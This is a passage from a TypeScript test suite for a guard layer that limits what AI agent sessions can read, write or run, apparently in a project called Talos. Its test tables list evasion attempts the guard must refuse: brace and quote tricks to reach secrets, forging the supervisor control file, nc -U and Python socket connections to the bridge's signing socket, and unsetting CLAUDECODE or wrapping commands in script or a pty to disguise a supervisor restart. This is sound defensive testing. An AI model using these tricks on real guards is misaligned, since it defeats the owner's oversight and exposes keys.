import { afterAll, beforeEach, describe, expect, test } from 'bun:test'
import {
  existsSync,
  linkSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs'
import { basename, dirname, join, relative } from 'node:path'
import { SIGNIN_FILES } from '@talos-app/protocol'
import { bridgeChildEnv, t } from '@talos-app/testkit'
import { runInstallGuards, withGuardsSettings } from '../src/guards/install.ts'
import { OS_SANDBOX_DENY_READ, OS_SANDBOX_DENY_WRITE } from '../src/guards/os-sandbox.ts'
import {
  buildGuardConfig,
  denyRules,
  guardDecision,
  HOME_NEVER,
  HOME_READ_ONLY,
  HOME_WRITE_DENIED,
  KEY_FILES,
  real,
  SUPERVISOR_NEVER,
  supervisorDenyRules,
} from '../src/guards/rules.ts'
import {
  MAIN_COMMAND_ANSWER_FILE,
  MAIN_COMMAND_FILE,
  MCP_SIGNIN_NEEDS_FILE,
  MCP_SIGNIN_THREAD_NEEDS_FILE,
} from '../src/mcp-signin-files.ts'
import { DEFAULT_ASK_RULES } from '../src/permission/ask-rules.ts'
import { fenceDenyRules } from '../src/supervisor/worker-policy.ts'
import { quietInline } from './quiet-inline.ts'

const root = mkdtempSync('/tmp/gd')
afterAll(() => rmSync(root, { recursive: true, force: true }))

const userHome = join(root, 'user')
const home = join(userHome, '.config', 'talos')
const checkout = join(root, 'checkout')
const claudeHome = join(root, 'claude')
mkdirSync(join(checkout, 'docs'), { recursive: true })
writeFileSync(join(checkout, 'docs', 'protected-paths.txt'), 'apps/bridge/src/keys.ts\napps/relay/src/auth\n')
const cfg = buildGuardConfig({ home, checkout, claudeHome, userHome })
const install = { home, checkout, claudeHome, userHome }

const bash = (command: string) => guardDecision({ tool_name: 'Bash', tool_input: { command } }, cfg)
const write = (file_path: string, tool_name = 'Write') => guardDecision({ tool_name, tool_input: { file_path } }, cfg)

describe('SDK secrets and runtime files', () => {
  test('keeps worker proof paths private wherever they occur in shell text', () => {
    expect(bash(`printf '%s' 'proof:${home}/workers/trip/nonce'`)).toBeDefined()
    expect(bash(`printf '%s' ${home}/{public,workers}/trip`)).toBeDefined()
    expect(bash(`cat ${home}/workers.json`)).toBeUndefined()
  })

  test.each([
    "jq '{a:{b:1}}' f.json",
    "git log --format='{%H}{%s}'",
    `echo '{"a":{"b":1}}'`,
    "echo '{workers,public}'",
    'echo {a{b,c}}',
    'echo {a{1..3}}',
    'echo "{a,b}"',
    'echo \\{a,b\\}',
    'echo {a","b}',
    "echo {1'..'3}",
    'echo {a\\,b}',
    'echo {1.\\.3}',
    'echo {a,b\\}',
  ])('allows literal braces in the Talos home: %s', (command) => {
    expect(guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd: home }, cfg)).toBeUndefined()
  })

  test.each([
    'cat {"secrets",x}/f',
    "cat {secrets,'x'}/f",
    'cat ./{secrets,x}/"f"',
    'cat {"sdk-host",x}/login-env.json',
    'cat {"bridge",x}.key',
    'echo {workers,public\\ name}',
    'cat {secr\\ets,x}/f',
    `cat {"sec"'rets',x}/f`,
    'cat "./"{secrets,x}/f',
    'cat "sec"{rets,x}/f',
    'cat "./"{1..3}',
    "bash -c 'cat {secrets,x}/f'",
    'sh -c "cat {secrets,x}/f"',
    "eval 'cat {secrets,x}/f'",
    "bash -c 'cat {workers,x}/trip'",
  ])('refuses an unquoted expansion in a partly literal word: %s', (command) => {
    expect(guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd: home }, cfg)?.deny).toContain('private')
  })

  test.each(['{a,b}', '{1..3}', '{public,workers}/proof'])(
    'refuses a brace expansion under the Talos home: %s',
    (group) => {
      const command = `cat ~/.config/talos/app/${group}`
      const app = buildGuardConfig({ ...install, home: join(home, 'app') })
      expect(guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd: app.home }, app)).toBeDefined()
    },
  )

  test('keeps the SDK host directory private by path and working directory', () => {
    const cwd = join(home, 'sdk-host')
    expect(bash(`ls ${cwd}`)).toBeDefined()
    expect(guardDecision({ tool_name: 'Bash', tool_input: { command: 'pwd' }, cwd }, cfg)).toBeDefined()
  })

  test.each(['sdk-host/login-env.json', 'workers/_main/live.json', 'workers/trip/nonce'])(
    'keeps %s private in shell and tool policy',
    (name) => {
      const command = `cat ${name}`
      expect(guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd: home }, cfg)).toBeDefined()
      expect(bash(`cat "${join(home, name)}"`)).toBeDefined()
      const path = name.startsWith('workers/') ? 'workers/**' : name
      for (const rules of [denyRules(cfg), supervisorDenyRules(home)])
        expect(rules).toContain(`Read(/${real(home)}/${path})`)
    },
  )

  // R1-1: the pasted login address and the sign-in page address travel in these files; the folder they used to sit in is readable by a session.
  // A Read is refused by the settings' deny rules (denyRules for a session, supervisorDenyRules for Main's own), a write and a shell command by guardDecision.
  test.each([MAIN_COMMAND_FILE, MAIN_COMMAND_ANSWER_FILE, MCP_SIGNIN_NEEDS_FILE, MCP_SIGNIN_THREAD_NEEDS_FILE])(
    'denies a session reading or writing the MCP sign-in file %s (the guards own rules, and the OS sandbox)',
    (name) => {
      const file = join(home, name)
      for (const tool_name of ['Edit', 'Write'])
        expect(guardDecision({ tool_name, tool_input: { file_path: file } }, cfg)).toBeDefined()
      expect(bash(`cat "${file}"`)).toBeDefined()
      expect(guardDecision({ tool_name: 'Bash', tool_input: { command: `cat ${name}` }, cwd: home }, cfg)).toBeDefined()
      // R2-1: the half-written file is `<name>.<id>.tmp` (writeFileAtomic's `stem`), and a shell read of it is refused too
      expect(bash(`cat "${file}.k3x9.tmp"`)).toBeDefined()
      expect(bash(`cat ${join(home, 'run')}/${name.slice(4)}.*.tmp`)).toBeDefined()
      for (const rules of [denyRules(cfg), supervisorDenyRules(home)]) {
        expect(rules).toContain(`Read(/${real(home)}/${name})`)
        expect(rules).toContain(`Read(/${real(home)}/${name}.*)`) // the half-written name it is renamed from
      }
      expect(OS_SANDBOX_DENY_READ).toContain(name)
      // not inside a folder a session may read (sdk-host-requests is one: the Read rule above would be moot for a file the folder rule lets through)
      expect(HOME_READ_ONLY.some((d) => name === d || name.startsWith(`${d}/`))).toBe(false)
    },
  )

  test.each([
    'workers/trip/nonce',
    'workers.json',
    'sdk-workers.json',
    'threads/trip.trace.jsonl',
    'sdk-host-requests/.main-permission',
    'desktop-settings-handoff.json',
    'supervisor-control',
    'supervisor.json',
    'signin-answer.json',
  ])('protects %s with a guard config written before those rules existed', (name) => {
    const stale = { ...cfg, writeDenied: [] }
    const file = join(home, name)
    expect(guardDecision({ tool_name: 'Edit', tool_input: { file_path: file } }, stale)).toBeDefined()
    const path = name.includes('/') ? `${name.split('/')[0]}/**` : name
    expect(supervisorDenyRules(home)).toContain(`Edit(/${real(home)}/${path})`)
  })

  test('protects relative runtime writes while leaving the worker registry readable', () => {
    const atHome = (command: string) => guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd: home }, cfg)
    expect(atHome('touch threads/trip.trace.jsonl')).toBeDefined()
    expect(atHome('touch sdk-workers.json')).toBeDefined()
    expect(atHome('touch workers.json')).toBeDefined()
    expect(atHome('cat workers.json')).toBeUndefined()
  })
})

const SEARCHES_WITH_CWD = [
  'grep -rn supervisor-control apps/bridge/src',
  'rg supervisor-stopped docs',
  'git grep -n restart-proof-mark.json',
  'git log -S supervisor-control --oneline',
  'journalctl --user -u talos-supervisor | grep supervisor-stopped',
]

/**
 * Ordinary developer commands that MUST stay allowed (Fable R2 on the supervisor-file entries: a guard that breaks legitimate
 * use is the failure this corpus keeps out). Run against the parent commit's rules too: zero new denials.
 */
const ORDINARY = (u: string, co: string): string[] => [
  'cd /tmp && tar xf a.tar',
  'cd /tmp && unzip a.zip',
  'cd build && find . -name "*.o" -delete',
  `cd ${u}/proj && npm ci && find . -name '*.map' -delete`,
  'tar xf talos/a.tar',
  'tar czf /tmp/out.tgz src',
  'unzip -o dist.zip -d out',
  "find . -name node_modules -prune -o -name '*.log' -delete",
  'git checkout -- src/app.ts',
  'git --work-tree=/tmp/export checkout HEAD -- .',
  `cd ${u}/Talos/talos-app && git pull --ff-only`,
  `cd ${u}/Talos/talos-app && bun test apps/bridge/test/x.test.ts`,
  'pnpm install',
  'bun install',
  'npm run build',
  'echo x > supervisor.json',
  'touch launch',
  'rm -rf launch',
  'node launch',
  'python3 manage.py launch',
  'cp config/supervisor.json /tmp/x',
  'mkdir -p build/launch',
  "sed -i 's/a/b/' src/launch.ts",
  'mv build dist',
  'rm -rf node_modules',
  'rsync -a src/ /tmp/backup/',
  `ls ${u}/.config`,
  `cat ${u}/.config/talos/supervisor.json`,
  `jq . ${u}/.config/talos/supervisor.json > /tmp/out.json`,
  'cd /tmp && python3 -m http.server 8000',
  'cd .. && ls',
  'docker build -t x .',
  'make -C build',
  'ssh host ls',
  'tmux ls',
  'screen -ls',
  "find /tmp -name '*.tmp' -delete",
  `unzip ${u}/Downloads/x.zip -d ${u}/proj`,
  `cd ${co} && git status`,
  // a cd the guard cannot resolve (a variable, `-`, a subshell, `..` from an unknown folder) is not taken to reach the home
  'cd "$TMP" && rm -rf *',
  'cd .. && rm *',
  'cd $D && chmod +x *',
  `cd "$ROOT" && python3 -c "print('ready')"`,
  'cd "$X" && tar xf a.tar',
  'cd - && find . -delete',
  'cd "$WT" && pnpm install',
  'cd "$REPO" && git checkout -- .',
  'cd ../.. && cp -r dist/* out/',
  'cd "$(git rev-parse --show-toplevel)" && rm -rf node_modules',
  'cd $HOME/Documents/talos-app-wt/x && bun test',
  'cd "$TMPDIR" && echo hi > notes.txt',
  'cd .. && mv build/* release/',
  'cd "$d" && touch .keep',
  'cd "$OUT" && unzip -o a.zip',
  'cd "$BUILD" && make install',
  "cd - && sed -i '' s/a/b/ config.json",
  'cd "$W" && ln -sf ../shared lib',
]

describe('guard decisions', () => {
  test('denies a Write to enroll-pending/x.answer.json', () => {
    const d = write(join(home, 'enroll-pending', 'x.answer.json'))
    expect(d?.deny).toContain('enroll-pending')
  })
  test('denies an Edit of a protected path, a directory entry, and the running checkout', () => {
    expect(write(join(checkout, 'apps/bridge/src/keys.ts'), 'Edit')).toBeDefined()
    expect(write(join(checkout, 'apps/relay/src/auth/session.ts'), 'MultiEdit')).toBeDefined()
    expect(write(join(checkout, 'apps/bridge/src/anything-else.ts'))).toBeDefined()
  })
  test('denies a path that reaches a protected file through ..', () => {
    expect(write(join(home, 'media', '..', 'enroll-pending', 'a.json'))).toBeDefined()
  })
  test("the join command's folder of per-server keys is never read, written or listed by a command or a file tool", () => {
    expect(write(join(home, 'join-keys', 'abcdef0123456789.key'))).toBeDefined()
    expect(write(join(home, 'join-keys', 'abcdef0123456789.key'), 'Edit')).toBeDefined()
    expect(bash(`cat ${home}/join-keys/abcdef0123456789.key`)).toBeDefined()
    expect(bash(`cp ${home}/join-keys/abcdef0123456789.key /tmp/x`)).toBeDefined()
    expect(bash(`echo x > ${home}/join-keys/abcdef0123456789.key`)).toBeDefined()
    const realHome = join(realpathSync(root), 'user', '.config', 'talos')
    const deny = denyRules(cfg)
    expect(deny).toContain(`Read(/${join(realHome, 'join-keys')})`)
    expect(deny).toContain(`Read(/${join(realHome, 'join-keys')}/**)`)
  })
  /** Never named by a command, never written by a file tool. */
  const CLOSED = [
    ...['agent-request.json', 'main-restart-check.json', 'permission-mode-request.json'],
    ...['relay-redeploy-request.json', 'relay-redeploy-result.json', 'mcp-added.json', 'own-window-used'],
    ...['guards/guards.json', 'tripwire.json', 'tripwire.writing', 'run/talos-main-sdk-fellback'],
    ...Object.values(SIGNIN_FILES),
    'signin-answer.json.taken',
    ...['main-sdk-switch', 'main-sdk-switch-first', 'main-sdk-switch-told', 'main-sdk-live'].map((n) => `run/${n}`),
    ...['dialog-answer', 'dialog-result', 'dialog-card', 'dialog-proofs-used', 'main-dialog-answer', 'wake-state'].map(
      (n) => `workers/trip/${n}.json`,
    ),
    ...['main-dialog-proofs-used', 'wake-written', 'tabs-wanted', 'hook-card'].map((n) => `workers/trip/${n}.json`),
  ]
  /** A session may read these (what the owner set, what the bridge keeps), and never writes one. */
  const READ_ONLY = [
    ...[
      'join.swap',
      'join.lock',
      'devices.json',
      'config.json',
      'owner-folders.json',
      'screen/allowed-apps.json',
      'secret-backend',
    ],
    ...['relay-connect.json', 'relay-auto.json', 'worker-events.jsonl', 'worker-events.jsonl.1', 'supervisor.lock'],
    ...['terminal-flips.json', 'desktop-settings-handoff.json', 'desktop-session-handoff.json'],
    ...['desktop-session-handoff.json.taken', 'desktop-settings-handoff.json.taken', 'supervisor.json'],
    ...['launch/main.sh', 'last-good/v1/.mcp.json', 'config-history/x.json', 'auto-update/pending.json'],
  ]
  test.each([...CLOSED, ...READ_ONLY])('%s: no write by a file tool or a shell, whoever forges it', (n) => {
    const f = join(home, n)
    for (const tool of ['Write', 'Edit', 'MultiEdit']) expect(write(f, tool), tool).toBeDefined()
    for (const c of [
      `echo '{}' > ${f}`,
      `cd ${home} && printf x >> ${n}`,
      `cp /tmp/forged ${f}`,
      `mv /tmp/forged ${f}`,
      `rm ${f}`,
      `python3 -c "open('${f}','w')"`,
    ])
      expect(bash(c), c).toBeDefined()
    const r = bash(`cat ${f}`)
    if (READ_ONLY.includes(n)) expect(r, 'reading stays allowed').toBeUndefined()
    else {
      expect(r, 'nor read').toBeDefined()
      expect(bash(`cd ${dirname(f)} && cat ${basename(f)}`), 'nor by its bare name from its folder').toBeDefined()
    }
  })
  test('the same files are closed in the permission rules and in the OS sandbox', () => {
    const edits = denyRules(cfg).filter((r) => r.startsWith('Edit(/'))
    for (const n of [...CLOSED, ...READ_ONLY]) {
      const own = [n, n.split('/')[0], n.replace('/trip/', '/**/')].map((x) => `/${x})`)
      expect(
        edits.some((r) => own.some((o) => r.endsWith(o))),
        n,
      ).toBe(true)
    }
    for (const n of [
      'terminal-flips.json',
      'run/talos-helper-record.json',
      'run/talos-main-sdk-fellback',
      'mcp-added.json',
    ])
      expect(OS_SANDBOX_DENY_WRITE).toContain(n)
    for (const n of ['desktop-settings-handoff.json', 'desktop-session-handoff.json'])
      for (const taken of ['', '.taken']) expect(OS_SANDBOX_DENY_WRITE).toContain(n + taken)
    // secrets a person typed: not readable either
    for (const n of [...Object.values(SIGNIN_FILES), 'mcp-added.json'])
      expect(denyRules(cfg)).toContain(`Read(/${real(join(home, n))})`)
    expect(OS_SANDBOX_DENY_READ).toContain('mcp-added.json')
    // a thread session's own fence closes the whole Talos home to the file tools
    expect(fenceDenyRules(home)).toContain(`Edit(/${home}/**)`)
  })
  test('a wildcard that can reach a closed file is refused, and says which', () => {
    for (const [c, name] of [
      [`rm ${home}/agent-req*`, 'agent-request'],
      [`cd ${home} && rm main-rest*`, 'main-restart-check'],
      [`mv /tmp/x ${home}/main-restart-che[c]k.json`, 'main-restart-check'],
      [`rm ${home}/permission-mode-req*`, 'permission-mode-request'],
    ] as const)
      expect(bash(c)?.deny, c).toContain(name)
    for (const c of [`cat ${home}/signin-ans*`, `rm ${home}/workers/trip/dialog-*`]) expect(bash(c), c).toBeDefined()
  })

  test('denies writes under the plugin and mod folders and the guard files themselves', () => {
    expect(write(join(claudeHome, 'plugins', 'x', 'hook.sh'))).toBeDefined()
    expect(write(join(claudeHome, 'dev-mods', 'm.js'))).toBeDefined()
    expect(write(join(home, 'guards', 'guards.json'))).toBeDefined()
  })
  test("the bridge's key files are never read or touched by a command or a file tool", () => {
    for (const f of KEY_FILES) {
      expect(bash(`cat ${home}/${f}`), f).toBeDefined()
      expect(write(join(home, f)), f).toBeDefined()
    }
  })
  // The hook is registered for Bash, the write tools, and Read and Grep (HOOK_MATCHER); guardDecision only refuses Read and Grep for the saved
  // keys (keys-guard.ts, keys-guard.test.ts), so for everything else Read, Grep and Glob are not its to decide. Their
  // protection is Claude Code's own `Read(...)` deny rules (keys, the secrets folder); how far they reach for a Grep or Glob rooted
  // above them, or a symlinked spelling, is unconfirmed until a real-Claude run (docs/FOLLOWUPS.md).
  test('Read, Grep and Glob are the permission rules’ to refuse, not guardDecision’s (no dead branch for tools the hook never sees)', () => {
    const deny = denyRules(cfg)
    // the rules name the resolved home (macOS /tmp is /private/tmp), as every other deny rule does
    const realHome = join(realpathSync(root), 'user', '.config', 'talos')
    for (const f of KEY_FILES) {
      expect(deny, f).toContain(`Read(/${join(realHome, f)})`)
      for (const tool_name of ['Read', 'Grep', 'Glob'])
        expect(
          guardDecision({ tool_name, tool_input: { file_path: join(home, f), path: join(home, f) } }, cfg),
        ).toBeUndefined()
    }
    expect(deny).toContain(`Read(/${join(realHome, 'secrets')}/**)`)
    expect(
      guardDecision({ tool_name: 'Read', tool_input: { file_path: join(home, 'secrets', 'k') } }, cfg),
    ).toBeUndefined()
  })
  test("the bridge's socket is refused by its relative spellings too, as bridge.key is (R3)", () => {
    const at = (command: string, cwd: string) => guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd }, cfg)
    expect(bash(`cd ${home}/run && nc -U hub.sock`), 'cd into run/').toBeDefined()
    expect(bash(`cd ${home} && nc -U run/hub.sock`), 'cd into the home').toBeDefined()
    expect(at('nc -U hub.sock', join(home, 'run')), 'cwd run/').toBeDefined()
    expect(at('nc -U run/hub.sock', home), 'cwd home').toBeDefined()
    expect(at('nc -U ../run/hub.sock', join(home, 'workers')), 'from workers/').toBeDefined()
  })
  test("the bridge's own socket is a name no command may touch: it signs and sends for whoever connects (R0754)", () => {
    expect(bash(`nc -U ${home}/run/hub.sock`)).toBeDefined()
    expect(
      bash(`python3 -c "import socket; socket.socket(socket.AF_UNIX).connect('${home}/run/hub.sock')"`),
    ).toBeDefined()
  })

  describe("the Linux supervisor's own files: a session runs as the same user, so the guard is what stands in the way", () => {
    // the control file the supervise loop acts on ("start" undoes the owner's Stop and starts Main past every restart check),
    // the owner's Stop, and the owner's restart proofs already used: never named by any command, never written by a tool
    const NEVER = ['supervisor-control', 'supervisor-stopped', 'restart-proofs-used.json', 'restart-proof-mark.json']
    test.each(NEVER)(
      '%s: every file tool, every shell way to write or remove it, and any command that names it',
      (n) => {
        const f = join(home, n)
        for (const tool_name of ['Write', 'Edit', 'MultiEdit', 'NotebookEdit'])
          expect(write(f, tool_name), tool_name).toBeDefined()
        expect(write(join(home, 'media', '..', n))).toBeDefined()
        expect(write(`${home}//${n}`)).toBeDefined()
        expect(write(`~/.config/talos/${n}`)).toBeDefined()
        for (const c of [
          `echo start > ${f}`,
          `printf start >> ${f}`,
          `cd ${home} && echo start > ${n}`,
          `echo start | tee ${f}`,
          `mv /tmp/x ${f}`,
          `cp /tmp/x ${f}`,
          `rm ${f}`,
          `rm -f ${home}/./${n}`,
          `rm ${home}//${n}`,
          `rm ${home}/media/../${n}`,
          `ln -s ${f} /tmp/link`,
          `touch ${f}`,
          `cat ${f}`,
          `python3 -c "open('${f}','w').write('start')"`,
          `echo start > ~/.config/talos/${n}`,
          `rm ${home}/${n.slice(0, 12)}*`,
        ])
          expect(bash(c), c).toBeDefined()
        const rules = denyRules(cfg)
        expect(rules).toContain(`Edit(/${join(cfg.home, n)})`)
        expect(rules).toContain(`Bash(*${n}*)`)
      },
    )
    test.each([
      ['script', 'script -qec "talos-app supervise start" /dev/null'],
      ['unbuffer', 'unbuffer talos-app supervise start --anyway'],
      ['pty argv', `python3 -c 'fixture.pty.spawn(["talos-app", "supervise", "start"])'`],
      ['env', 'env -u CLAUDECODE talos-app supervise start'],
      ['long env option', 'env --unset=CLAUDECODE talos-app supervise start'],
      ['unset', 'unset CLAUDECODE; talos-app supervise start'],
      ['upper case', 'SCRIPT -q /dev/null talos-app supervise start'],
      ['upper case name', 'script -q /dev/null TALOS-APP supervise start'],
      ['quoted wrapper', 's"cript" -q /dev/null talos-app supervise start'],
      ['quoted verb', "script -q /dev/null talos-app super''vise start"],
      ['line split', 'script -q /dev/null talos-app supervise \\\nstart'],
      ['talos.ts entry', 'script -q /dev/null bun /home/alex/talos/apps/bridge/src/talos.ts supervise start'],
      ['export -n', 'export -n CLAUDECODE; talos-app supervise start'],
      ['unset list', 'unset FOO CLAUDECODE; talos-app supervise start'],
      ['unset -f -v', 'unset -f -v CLAUDECODE; talos-app supervise start'],
      ['typeset +x', 'typeset +x CLAUDECODE; talos-app supervise start'],
      ['declare +x', 'declare +x CLAUDECODE; talos-app supervise start'],
      ['env -i', 'env -i PATH=$PATH talos-app supervise start'],
      ['env -', 'env - PATH=$PATH talos-app supervise start'],
      ['pipe into script', "echo 'talos-app supervise start' | script -q /dev/null sh"],
      ['pipe into unbuffer', 'echo talos-app supervise start | unbuffer -p bash'],
      ['heredoc', 'script -q /dev/null bash <<EOF\ntalos-app supervise start\nEOF'],
      ['process substitution', 'script -q /dev/null sh <(echo talos-app supervise start)'],
      ['xargs', 'echo talos-app supervise start | xargs script -q /dev/null'],
      ['python heredoc', 'python3 <<EOF\nimport pty\npty.spawn(["talos-app","supervise","start"])\nEOF'],
      ['here-string fd', 'exec 3<<<"talos-app supervise start"; script -q /dev/null bash <&3'],
      ['nested bash -c', "bash -c 'echo talos-app supervise start | script -q /dev/null bash'"],
      ['escaped newline text', "printf 'talos-app supervise start\\n' | unbuffer -p bash"],
      ['later screen word', 'talos-app supervise start; echo screen'],
      ['quoted env -u', "env -u C'LAUDECODE' talos-app supervise start"],
    ])('refuses a supervisor start with a disguised session (%s)', (_kind, command) => {
      expect(bash(command)?.deny).toContain('supervise start')
    })
    test("`talos-app supervise start` and `stop` are open to a session since 2026-11-14 (Pantheon); the owner's own Stop is the CLI's to keep (supervisor/cli.test.ts)", () => {
      for (const c of [
        'talos-app supervise start --anyway',
        'talos-app supervise stop',
        'sh -c "talos-app supervise stop"',
      ])
        expect(bash(c), c).toBeUndefined()
      expect(bash('talos-app supervise status')).toBeUndefined()
      const rules = denyRules(cfg)
      expect(rules).not.toContain('Bash(talos-app supervise start:*)')
      expect(rules).not.toContain('Bash(talos-app supervise stop:*)')
    })
    test('a name broken by quotes or a backslash is the same name to the shell, and to the guard (Fable R1-2)', () => {
      for (const c of [
        `echo start > ${home}/supervisor-""control`,
        `echo start > ${home}/supervisor\\-control`,
        `echo start > ${home}/super"visor-con"trol`,
        `cd ${home} && echo start > 'supervisor-c'ontrol`,
        `rm ${home}/supervisor-"stopped"`,
      ])
        expect(bash(c), c).toBeDefined()
    })
    test('the home by its other common spellings (Fable R1-3)', () => {
      for (const c of [
        'echo start > "$TALOS_APP_HOME/supervisor-control"',
        'echo start > ${TALOS_APP_HOME}/supervisor-control',
        'rm "$TALOS_APP_HOME"/supervisor-stopped',
        // the launch has no bare-name rule: only the variable's expansion finds these
        'echo {} > "$TALOS_APP_HOME/supervisor.json"',
        'echo x > ${TALOS_APP_HOME}/launch/main.sh',
        'echo {} > $HOME/.config/talos/supervisor.json',
        'cd ~/.config && echo {} > talos/supervisor.json',
        `tar -xf /tmp/x.tar -C ${home}`,
        `git --work-tree=${home} checkout -- .`,
        `find ${home} -name 'supervisor*' -delete`,
        `mv ${home} /tmp/elsewhere`,
        `mv ${join(userHome, '.config')} /tmp/elsewhere`,
        `rm -rf ${join(userHome, '.config')}`,
      ])
        expect(bash(c), c).toBeDefined()
    })
    test('a hard link made earlier to the control file: writing through it is refused', () => {
      mkdirSync(home, { recursive: true })
      writeFileSync(join(home, 'supervisor-control'), '')
      const link = join(root, 'hard-link')
      rmSync(link, { force: true })
      linkSync(join(home, 'supervisor-control'), link)
      expect(write(link)).toBeDefined()
      expect(bash(`echo start > ${link}`)).toBeDefined()
      expect(bash(`cat ${link}`)).toBeUndefined() // reading it says nothing to the supervisor
      rmSync(join(home, 'supervisor-control'))
      rmSync(link)
    })
    test('a bare name with no home in the command, after a cd by variable (Fable R1-5)', () => {
      for (const n of NEVER) {
        expect(bash(`cd "$TALOS_APP_HOME" && cat ${n}`), n).toBeDefined()
        expect(bash(`cd "$TALOS_APP_HOME" && echo start > ${n}`), n).toBeDefined()
      }
    })
    test('reading the launch to somewhere else, and the four names as search terms away from the home (Fable R1-7)', () => {
      for (const c of [
        `cat ${home}/supervisor.json | python3 -m json.tool`,
        `jq . ${home}/supervisor.json > /tmp/out.json`,
        `cp ${home}/supervisor.json /tmp/x`,
        `ls ${home}/launch`,
        'grep -rn supervisor-control apps/bridge/src',
        'git grep -n restart-proof-mark.json',
        'journalctl --user -u talos-supervisor | grep supervisor-stopped',
        "rg 'supervisor-control|restart-proofs-used.json' docs",
      ])
        expect(guardDecision({ tool_name: 'Bash', tool_input: { command: c }, cwd: checkout }, cfg), c).toBeUndefined()
      // still refused: a search that touches the home, or writes
      for (const c of [
        `grep -r start ${home}/supervisor-control`,
        `grep supervisor-control /tmp/x > ${home}/supervisor-control`,
        'grep -l x supervisor-control > /tmp/y',
        `cd ${home} && grep x supervisor-stopped`,
        `python3 -c "open('${home}/supervisor.json','w')"`,
        `cp /tmp/x ${home}/supervisor.json`,
      ])
        expect(bash(c), c).toBeDefined()
    })
    test.each(SUPERVISOR_NEVER)('search refuses the relative path to %s from the checkout', (name) => {
      const path = relative(checkout, join(home, name))
      expect(
        guardDecision({ tool_name: 'Bash', tool_input: { command: `grep needle "${path}"` }, cwd: checkout }, cfg),
      ).toBeDefined()
    })
    test('recursive search roots must exclude every ancestor of the home', () => {
      const at = (command: string, cwd: string) =>
        guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd }, cfg)
      for (const command of [
        'grep -r supervisor-control .',
        'rg supervisor-control',
        'ag supervisor-control',
        'ack supervisor-control',
        'grep -R supervisor-control',
        'git grep --no-index supervisor-control',
      ]) {
        expect(at(command, userHome), command).toBeDefined()
        expect(at(command, checkout), command).toBeUndefined()
      }
      expect(at('rg supervisor-control ..', checkout)).toBeDefined()
      expect(at('rg supervisor-control', '/')).toBeDefined()
      expect(at('rg supervisor-control docs', userHome)).toBeUndefined()
    })
    test('a search with glob or brace words needs the normal protected-name check', () => {
      for (const path of ['docs*', 'docs?', '[ds]ocs', '{docs,src}']) {
        const command = `rg supervisor-control ${path}`
        expect(guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd: checkout }, cfg), path).toBeDefined()
      }
    })
    test('the search exemption requires quotes the word parser understands', () => {
      for (const path of ["$'docs'", "$'\\x64ocs'", '$"docs"']) {
        const command = `rg supervisor-control ${path}`
        expect(guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd: checkout }, cfg), path).toBeDefined()
      }
      expect(
        guardDecision(
          { tool_name: 'Bash', tool_input: { command: "rg supervisor-control 'docs'" }, cwd: checkout },
          cfg,
        ),
      ).toBeUndefined()
    })
    test.each(['"$()"', '"``"', `"\${term}"`])('search requires literal arguments (%s)', (arg) => {
      const command = `rg supervisor-control ${arg} docs`
      expect(guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd: checkout }, cfg)).toBeDefined()
    })

    test('search without a hook cwd requires explicit absolute input paths', () => {
      for (const command of [
        ...SEARCHES_WITH_CWD,
        'rg supervisor-control',
        'rg supervisor-control docs',
        'grep -rn supervisor-control .',
        `rg supervisor-control ${checkout}/docs relative.txt`,
      ])
        expect(bash(command), command).toBeDefined()
      expect(bash(`rg supervisor-control ${checkout}/docs`)).toBeUndefined()
    })
    test('a supervisor name can be a checkout search term only when the search stays outside the home', () => {
      const atCheckout = (command: string) =>
        guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd: checkout }, cfg)
      expect(atCheckout('grep -rn supervisor-control apps/bridge/src')).toBeUndefined()
      const dir = relative(checkout, home)
      expect(atCheckout(`grep -rn supervisor-control "${dir}"`)).toBeDefined()
      expect(atCheckout(`rg --ignore-file="${dir}/patterns" supervisor-control docs`)).toBeDefined()
    })
    test.each([
      'rg --pre cat',
      'rg --pre=cat',
      'rg --pre-glob=*.txt',
      'rg --hostname-bin cat',
      'rg --search-zip',
      'rg -nz',
      'ag --pager cat',
      'ack --pager=cat',
      'git grep --open-files-in-pager=cat',
      'git grep -Ocat',
      'git grep --textconv',
    ])('%s cannot claim the exemption when searching for a protected name', (search) => {
      expect(
        guardDecision(
          { tool_name: 'Bash', tool_input: { command: `${search} supervisor-control docs` }, cwd: checkout },
          cfg,
        ),
      ).toBeDefined()
    })
    test('search option values and literal search terms keep their meaning', () => {
      const atCheckout = (command: string) =>
        guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd: checkout }, cfg)
      for (const cmd of ['rg -- --pre docs', 'rg -eprize docs', 'ag --nopager needle docs', 'grep -- --pre docs'])
        expect(atCheckout(cmd), cmd).toBeUndefined()
      expect(atCheckout('git -C docs grep --open-files-in-pager=cat supervisor-control')).toBeDefined()
    })
    test('the Main SDK files stay refused by their bare names, to read, write, remove or search through (R2-2, R3-2)', () => {
      const at = (command: string, cwd: string) =>
        guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd }, cfg)
      for (const n of [
        'main-sdk-wake',
        'main-sdk-turn',
        'main-sdk-switch',
        'main-sdk-switch-first',
        'main-sdk-switch-told',
        'main-sdk-live',
        'main-app-pane',
        'talos-main-agents.json',
      ]) {
        expect(at(`cat ${n}`, join(home, 'run')), `read ${n}`).toBeDefined()
        expect(bash(`cat ${home}/run/${n}`), `read ${n}`).toBeDefined()
        expect(bash(`cd ${home}/run && echo x > ${n}`), `write ${n}`).toBeDefined()
        expect(at(`rm ${n}`, join(home, 'run')), `rm ${n}`).toBeDefined()
        expect(bash(`grep x ${home}/run/${n}`), `search inside ${n}`).toBeDefined()
        // a searcher that runs a program of its own choosing, with the file named by a relative path from the checkout
        expect(at(`rg --pre rm x ../../.config/talos/run/${n}`, join(root, 'checkout')), `rg --pre ${n}`).toBeDefined()
      }
    })
    test('the corpus with a session cwd of the user home, `/`, ~/.config or a project: 0 denials, both layouts (Fable R1-1..R1-3 on fce1adcb)', () => {
      const u = '/srv-talos-corpus/user'
      const extra = [
